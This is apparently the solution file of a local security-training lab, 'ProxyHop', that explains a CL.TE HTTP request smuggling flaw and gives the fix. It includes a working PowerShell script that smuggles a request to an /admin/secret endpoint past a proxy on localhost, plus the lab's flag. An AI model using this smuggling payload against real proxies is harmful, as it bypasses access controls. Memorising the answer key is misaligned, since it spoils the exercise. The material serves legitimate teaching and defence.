# ProxyHop — Solution

> Locked until every bug is found (or you give up). Unlock with
> `bountylab solution proxyhop`.

Start with `bountylab start proxyhop`.

---

## 1. `cl-te-smuggling` (critical, CWE-444, 600 points)

**Root cause:** the front proxy only inspects the first request line, then
pipes raw bytes. The backend (Node `http`) prefers `Transfer-Encoding` over
`Content-Length`, so the bytes after the chunked terminator are parsed as a
new request - one the proxy never checked.

Send this raw request (PowerShell):

```powershell
$client = New-Object System.Net.Sockets.TcpClient('127.0.0.1', 18103)
$stream = $client.GetStream()
$payload = @"
POST / HTTP/1.1
Host: 127.0.0.1:18103
Content-Length: 4
Transfer-Encoding: chunked

0

GET /admin/secret HTTP/1.1
Host: 127.0.0.1:18103

"@ -replace "`n", "`r`n"
$bytes = [Text.Encoding]::ASCII.GetBytes($payload)
$stream.Write($bytes, 0, $bytes.Length)
$stream.Flush()
$stream.ReadTimeout = 2000
Start-Sleep -Milliseconds 600
$buffer = New-Object byte[] 65536
$total = ''
try { while ($true) { $read = $stream.Read($buffer, 0, $buffer.Length); if ($read -le 0) { break }; $total += [Text.Encoding]::ASCII.GetString($buffer, 0, $read) } } catch {}
$total
$client.Close()
```

The response contains two HTTP responses: the `POST /` landing page and
the smuggled `GET /admin/secret`:

```
FLAG(r3qu3st_smuggl1ng_byp4ss3s_th3_pr0xy_ch3ck)
```

**Fix:** reject requests that carry both `Content-Length` and
`Transfer-Encoding`, normalize the request in the proxy (re-frame it, do
not pipe raw bytes), and never make the backend's authorization depend on
the proxy.

---

## Flags

Submit with `bountylab submit proxyhop "<flag>"`.
